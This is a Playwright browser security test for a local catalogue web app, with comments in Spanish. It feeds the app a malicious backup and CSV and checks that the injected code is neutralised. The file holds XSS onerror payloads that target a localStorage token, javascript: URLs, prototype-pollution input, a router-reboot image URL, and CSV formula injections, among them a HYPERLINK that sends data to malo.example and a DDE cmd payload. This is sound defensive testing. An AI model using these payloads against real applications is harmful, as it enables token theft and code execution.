// Prueba de seguridad en un navegador real (Chrome sin pantalla, con Playwright).
// Abre la app servida en local, mete datos maliciosos por las mismas puertas que
// usaría un atacante (restaurar una copia .json, pegar un CSV) y comprueba que:
//   - no se ejecuta ningún código inyectado;
//   - no se puede leer el token de otra app del dominio (habitos_v1_hab);
//   - la política de seguridad (CSP) no rompe la app ni avisa de bloqueos;
//   - el CSV exportado neutraliza las fórmulas;
//   - las imágenes de otras webs de un archivo importado se avisan y se pueden quitar;
//   - las imágenes que apuntan a tu red local (router, NAS…) se descartan;
//   - sin conexión, la app sale de su propia caché.
// Uso:  node tests/navegador.mjs        (necesita Playwright: npm i -D playwright)
import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import os from 'node:os';
import { fileURLToPath } from 'node:url';
import { createRequire } from 'node:module';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');

async function loadPlaywright() {
  try { return await import('playwright'); } catch (e) { }
  const req = createRequire(import.meta.url);
  for (const p of [process.env.PLAYWRIGHT_PATH, '/opt/npm-tools/node_modules/playwright'].filter(Boolean)) {
    try { return req(p); } catch (e) { }
  }
  console.log('⏭  Playwright no está instalado: se salta la prueba de navegador (npm i -D playwright).');
  process.exit(0);
}

const TYPES = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript', '.json': 'application/json', '.webmanifest': 'application/manifest+json', '.png': 'image/png' };
function serve() {
  return new Promise(res => {
    const srv = http.createServer((q, r) => {
      let p = decodeURIComponent(new URL(q.url, 'http://x').pathname);
      if (p.endsWith('/')) p += 'index.html';
      const f = path.join(ROOT, p);
      if (!f.startsWith(ROOT) || !fs.existsSync(f)) { r.writeHead(404); return r.end(); }
      r.writeHead(200, { 'content-type': TYPES[path.extname(f)] || 'application/octet-stream' });
      fs.createReadStream(f).pipe(r);
    }).listen(0, '127.0.0.1', () => res(srv));
  });
}

// Cada carga útil, si llegara a ejecutarse, apunta en window.__pwned qué ha conseguido
// y el token de Hábitos que habría podido robar.
const P = tag => `window.__pwned=(window.__pwned||[]).concat('${tag}:'+localStorage.getItem('habitos_v1_hab'))`;
const IMG = tag => `<img src=x onerror="${P(tag)}">`;
const VALOR_HABITOS = 'valor-falso-de-prueba';

function maliciousBackup() {
  const badField = `"><img src=x onerror="${P('id-campo')}">`;
  const c = {
    id: 'c1', name: `Malo ${IMG('nombre')}`, icon: IMG('icono'),
    fields: [
      { id: 'f1', name: `Nombre ${IMG('nombre-campo')}`, type: 'text', showOnCard: true },
      { id: badField, name: 'Cat', type: 'select', showOnCard: true, options: [{ id: 'o1', label: 'A', color: `red"><img src=x onerror="${P('color')}">` }] },
      { id: '__proto__', name: 'Proto', type: 'select', showOnCard: true, options: [{ id: 'inc', label: 'P', color: '#123456' }] },
      { id: 'f4', name: 'Web', type: 'url', showOnCard: true },
      { id: 'f5', name: 'Fecha', type: 'date', showOnCard: true },
      { id: 'f6', name: 'Nota', type: 'rating', showOnCard: true },
      { id: 'f7', name: 'Foto', type: 'image', showOnCard: false },
      { id: 'f8', name: 'Raro', type: '<script>', showOnCard: true },
    ],
    items: [
      { id: 'i1', created: '2026-01-01T00:00:00Z', updated: '2026-01-01T00:00:00Z', values: { f1: 'Uno', f4: `javascript:${P('url')}`, [badField]: 'o1', f6: 5, f7: `javascript:${P('img')}` } },
      { id: `i2"><img src=x onerror="${P('id-ficha')}">`, created: 'x', updated: 'x', values: { f1: 'Dos', f4: 'https://example.org/ok', f5: `<img src=x onerror="${P('fecha-valor')}">` } },
      { id: 'i3', values: { f1: 'Tres', f7: 'https://rastreo.example/pixel.gif?quien=yo' } },
      { id: 'i4', values: { f1: 'Cuatro', f7: 'http://192.168.1.1/cgi-bin/reboot.png' } },
    ],
    views: [{ id: `v1"><img src=x onerror="${P('id-vista')}">`, name: 'Vista', search: '', facets: {}, adv: null, advOn: true, facetJoin: 'AND' }],
    settings: {},
    ui: {
      search: '', facets: { f6: { min: IMG('min') } },
      adv: { type: 'group', op: 'AND', not: false, children: [{ type: 'cond', field: 'f5', op: 'on', value: IMG('fecha-filtro') }] },
      advOn: true, facetJoin: 'AND', sort: { field: '_title', dir: 1 }, layout: 'table', collapsed: {},
    },
  };
  return JSON.stringify({ app: 'catalogo', currentId: 'c1', catalogs: [c] });
}

let fails = 0;
const ok = (cond, msg) => { console.log(`${cond ? '✅' : '❌'} ${msg}`); if (!cond) fails++; };

const { chromium } = await loadPlaywright();
const srv = await serve();
const base = `http://127.0.0.1:${srv.address().port}/`;
const browser = await chromium.launch({ executablePath: fs.existsSync('/usr/bin/google-chrome') ? '/usr/bin/google-chrome' : undefined });
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'catalogo-'));

try {
  const ctx = await browser.newContext({ serviceWorkers: 'block', acceptDownloads: true });
  const page = await ctx.newPage();
  const violations = [], errors = [], external = [];
  page.on('console', m => { if (m.type() === 'error') errors.push(m.text()); });
  page.on('pageerror', e => errors.push(String(e)));
  page.on('request', r => { const u = r.url(); if (!u.startsWith(base) && !u.startsWith('data:') && !u.startsWith('blob:')) external.push(u); });
  // Cualquier intento de llegar a la web «de rastreo» o al router de casa queda apuntado y se corta
  await ctx.route(/rastreo\.example|192\.168\.1\.1/, r => { external.push(r.request().url()); r.abort(); });
  await page.addInitScript(tok => {
    localStorage.setItem('habitos_v1_hab', tok);
    document.addEventListener('securitypolicyviolation', e => (window.__csp = window.__csp || []).push(e.violatedDirective + ' ' + e.blockedURI));
  }, VALOR_HABITOS);

  // 1) Arranque normal: la app funciona con la CSP puesta
  await page.goto(base);
  await page.waitForSelector('.card');
  ok(await page.locator('.card').count() === 14, 'La app arranca con los 14 juegos de ejemplo');
  const csp = await page.locator('meta[http-equiv="Content-Security-Policy"]').getAttribute('content').catch(() => null);
  ok(!!csp, 'Hay política de seguridad (CSP) en <meta>');
  // uso normal: abrir ficha, editor, filtro avanzado, añadir varias, resumen
  await page.locator('.card').first().click(); await page.waitForSelector('.dtitle');
  await page.click('[data-act="det-edit"]'); await page.waitForSelector('[data-act="ed-save"]');
  await page.keyboard.press('Escape');
  await page.click('[data-act="adv"]'); await page.waitForSelector('#adv-live'); await page.keyboard.press('Escape');
  await page.click('[data-act="stats"]'); await page.waitForSelector('.bar-row'); await page.keyboard.press('Escape');

  // foto desde el móvil/PC: se reduce y se guarda como data:image/jpeg
  await page.click('[data-act="new-item"]');
  await page.locator('[data-ch="ed-img"]').first().setInputFiles(path.join(ROOT, 'icon-192.png'));
  await page.waitForSelector('.imgbox img');
  await page.locator('.fld .inp').first().fill('Juego con foto');
  await page.click('[data-act="ed-save"]:not([data-v])');
  await page.waitForSelector('.dimg');
  ok((await page.locator('.dimg').getAttribute('src')).startsWith('data:image/jpeg;base64,'), 'Subir una foto a una ficha sigue funcionando con la CSP');
  await page.keyboard.press('Escape');

  // 2) Añadir varias con un CSV que trae fórmulas, y exportar el CSV
  await page.click('[data-act="bulk"]');
  await page.fill('#bulk-text', 'Nombre;Notas\n=HYPERLINK("http://malo.example/?d="&A1;"pulsa");@SUM(1+1)\n+cmd|\' /C calc\'!A0;-2+3\n\'=ya-protegido;normal');
  await page.waitForFunction(() => !document.querySelector('#bulk-go').disabled);
  await page.click('#bulk-go');
  await page.click('[data-act="menu"]'); await page.click('[data-act="io"]');
  const [dl] = await Promise.all([page.waitForEvent('download'), page.click('[data-act="exp-csv"][data-v="all"]')]);
  const csvPath = path.join(tmp, 'out.csv'); await dl.saveAs(csvPath);
  const csv = fs.readFileSync(csvPath, 'utf8').replace(/^\uFEFF/, '');
  const cells = csv.split(/\r\n/).flatMap(l => l.split(';')).map(s => s.replace(/^"|"$/g, ''));
  const risky = cells.filter(s => /^[=+\-@\t\r]/.test(s) && !/^-?\d+([.,]\d+)?$/.test(s));
  ok(risky.length === 0, `CSV exportado sin fórmulas activas${risky.length ? ' → ' + risky.join(' | ') : ''}`);
  ok(cells.includes("'=ya-protegido"), 'Un valor que ya venía con apóstrofo no se duplica al reimportar y exportar');
  await page.keyboard.press('Escape');

  // 3) Restaurar una copia de seguridad maliciosa («Reemplazar todo»)
  const bad = path.join(tmp, 'copia-maliciosa.json'); fs.writeFileSync(bad, maliciousBackup());
  await page.click('[data-act="menu"]'); await page.click('[data-act="io"]');
  const [fc] = await Promise.all([page.waitForEvent('filechooser'), page.click('[data-act="imp-json"]')]);
  await fc.setFiles(bad);
  await page.waitForSelector('#dlg-root h3:has-text("Imágenes de otras webs")');
  ok(await page.locator('#dlg-root .dmsg b', { hasText: 'rastreo.example' }).count() === 1 && await page.locator('#dlg-root .dmsg', { hasText: '192.168' }).count() === 0, 'Avisa de la imagen de otra web (y la de la red local ni siquiera llega)');
  await page.click('[data-dlgb="2"]'); // Quitarlas
  await page.waitForSelector('#dlg-root h3:has-text("Copia de seguridad")');
  await page.click('[data-dlgb="2"]'); // Reemplazar todo
  await page.waitForTimeout(400);
  // pasear por todas las pantallas donde aparecen esos datos
  for (const sel of ['[data-act="layout"][data-v="cards"]', '[data-act="layout"][data-v="list"]', '[data-act="layout"][data-v="table"]']) { await page.click(sel); await page.waitForTimeout(100); }
  await page.click('[data-act="catalogs"]').catch(() => { }); await page.waitForTimeout(100); await page.keyboard.press('Escape');
  await page.click('[data-act="adv"]').catch(() => { }); await page.waitForTimeout(100); await page.keyboard.press('Escape');
  await page.click('[data-act="stats"]').catch(() => { }); await page.waitForTimeout(100); await page.keyboard.press('Escape');
  await page.click('[data-act="schema"]').catch(() => { }); await page.waitForTimeout(100); await page.keyboard.press('Escape');
  const opens = page.locator('[data-act="open"]');
  for (let i = 0; i < await opens.count(); i++) { await opens.nth(i).click().catch(() => { }); await page.waitForTimeout(80); await page.click('[data-act="det-edit"]').catch(() => { }); await page.waitForTimeout(80); await page.keyboard.press('Escape'); }
  await page.click('[data-act="layout"][data-v="table"]');
  await page.locator('[data-act="clear-all"]').first().click();
  await page.waitForSelector('.tbl tbody tr');
  const hrefs = await page.$$eval('a[href]', as => as.map(a => a.getAttribute('href')));
  ok(hrefs.length > 0 && hrefs.every(h => /^(https?:|mailto:)/i.test(h)), `Solo hay enlaces http/https/mailto (${hrefs.join(', ') || 'ninguno'})`);
  ok(await page.locator('td span[title^="Enlace no permitido"]').count() === 1, 'El enlace javascript: se muestra como texto, sin enlace');
  // intento de contaminar Object.prototype a través de un campo llamado __proto__
  const protoChip = page.locator('[data-act="facet"][data-v="inc"]');
  if (await protoChip.count()) await protoChip.first().click().catch(() => { });
  await page.waitForTimeout(200);

  const pwned = await page.evaluate(() => window.__pwned || []);
  ok(pwned.length === 0, `Ningún código inyectado se ha ejecutado${pwned.length ? ' → ' + pwned.join(', ') : ''}`);
  ok(!pwned.some(s => s.includes(VALOR_HABITOS)), 'Nadie ha leído el token de Hábitos (habitos_v1_hab)');
  ok(await page.evaluate(() => ({}).inc === undefined), 'Object.prototype no se ha contaminado (__proto__)');
  const srcs = await page.$$eval('img[src]', is => is.map(i => i.getAttribute('src')));
  ok(srcs.every(s => /^(https?:|data:image\/)/i.test(s)), 'Las imágenes solo usan http/https o data:image');
  ok(await page.locator('.cat-btn').count() === 1, 'La app sigue funcionando tras importar la copia maliciosa');
  // 4) Lo que intentó bloquear la CSP (debería ser nada: los datos ya llegan limpios)
  const cspV = await page.evaluate(() => window.__csp || []);
  ok(cspV.length === 0, `Sin avisos de la CSP${cspV.length ? ' → ' + cspV.join(' | ') : ''}`);
  ok(external.length === 0, `Sin conexiones a otros dominios${external.length ? ' → ' + external.join(', ') : ''}`);
  const realErrors = errors.filter(e => !/Failed to load resource/.test(e));
  ok(realErrors.length === 0, `Sin errores de JavaScript${realErrors.length ? ' → ' + realErrors.join(' | ') : ''}`);

  // 4b) Segunda barrera: aunque algo se colara en la página, la CSP no deja ejecutarlo
  await page.evaluate(() => { const d = document.createElement('div'); d.innerHTML = '<img src="x" onerror="window.__cspFallo=1"><a href="javascript:window.__cspFallo=2" id="jsx">x</a>'; document.body.append(d); const s = document.createElement('script'); s.textContent = 'window.__cspFallo=3'; document.body.append(s); });
  await page.click('#jsx').catch(() => { }); await page.waitForTimeout(300);
  ok(await page.evaluate(() => window.__cspFallo === undefined), 'La CSP bloquea por sí sola código inyectado (onerror, javascript:, <script> añadido)');
  ok((await page.evaluate(() => window.__csp || [])).length >= 2, 'La CSP registra esos intentos bloqueados');

  // 4c) El service worker (uso sin conexión) se registra con la CSP puesta
  const ctxSW = await browser.newContext();
  const pSW = await ctxSW.newPage();
  await pSW.goto(base); await pSW.waitForSelector('.card');
  const swOk = await pSW.evaluate(() => Promise.race([navigator.serviceWorker.ready.then(r => !!r.active), new Promise(r => setTimeout(() => r(false), 5000))]));
  ok(swOk, 'El service worker (modo sin conexión) se registra con la CSP');
  // Otra «app» del dominio deja en SU caché una página falsa de Catálogo: sin conexión no debe usarse
  await pSW.evaluate(async b => { const c = await caches.open('otra-app-v1'); await c.put(b + 'otra-pagina.html', new Response('<p id=trampa>falsa</p>', { headers: { 'content-type': 'text/html' } })); }, base);
  await pSW.reload(); await pSW.waitForSelector('.card');
  await ctxSW.setOffline(true);
  await pSW.goto(base + 'otra-pagina.html'); await pSW.waitForSelector('.card', { timeout: 5000 }).catch(() => { });
  ok(await pSW.locator('.card').count() > 0 && await pSW.locator('#trampa').count() === 0, 'Sin conexión la app abre desde su propia caché, no desde la de otra app');
  await ctxSW.close();

  // 4d) Importar un catálogo con imagen de otra web y elegir «Conservarlas»: se muestra (lo decide el usuario)
  const ctxK = await browser.newContext({ serviceWorkers: 'block' });
  const pK = await ctxK.newPage();
  await ctxK.route('https://rastreo.example/**', r => r.fulfill({ status: 200, contentType: 'image/png', body: fs.readFileSync(path.join(ROOT, 'icon-192.png')) }));
  await pK.goto(base); await pK.waitForSelector('.card');
  const one = path.join(tmp, 'catalogo.json');
  fs.writeFileSync(one, JSON.stringify({ app: 'catalogo', catalog: { name: 'Con foto', fields: [{ id: 'n', name: 'Nombre', type: 'text' }, { id: 'p', name: 'Foto', type: 'image' }], items: [{ id: 'a', values: { n: 'A', p: 'https://rastreo.example/a.png' } }] } }));
  await pK.click('[data-act="menu"]'); await pK.click('[data-act="io"]');
  const [fk] = await Promise.all([pK.waitForEvent('filechooser'), pK.click('[data-act="imp-json"]')]);
  await fk.setFiles(one);
  await pK.waitForSelector('#dlg-root h3:has-text("Imágenes de otras webs")');
  await pK.click('[data-dlgb="1"]'); // Conservarlas
  await pK.waitForSelector('.card img');
  ok((await pK.locator('.card img').getAttribute('src')) === 'https://rastreo.example/a.png', 'Si eliges «Conservarlas», la imagen se mantiene');
  await ctxK.close();

  // 5) Abrir la app dentro de un marco (clickjacking): no debe mostrarse
  const page2 = await ctx.newPage();
  await page2.setContent(`<iframe id="f" src="${base}" width="800" height="600"></iframe>`);
  await page2.waitForTimeout(1200);
  const framedUI = await page2.frameLocator('#f').locator('.top, .card, .lrow, .tbl').count();
  ok(framedUI === 0, 'Dentro de un marco ajeno la app no muestra datos');
} finally {
  await browser.close(); srv.close();
}
console.log(fails ? `\n❌ ${fails} comprobación(es) fallida(s)` : '\n✅ Prueba de navegador superada');
process.exit(fails ? 1 : 0);
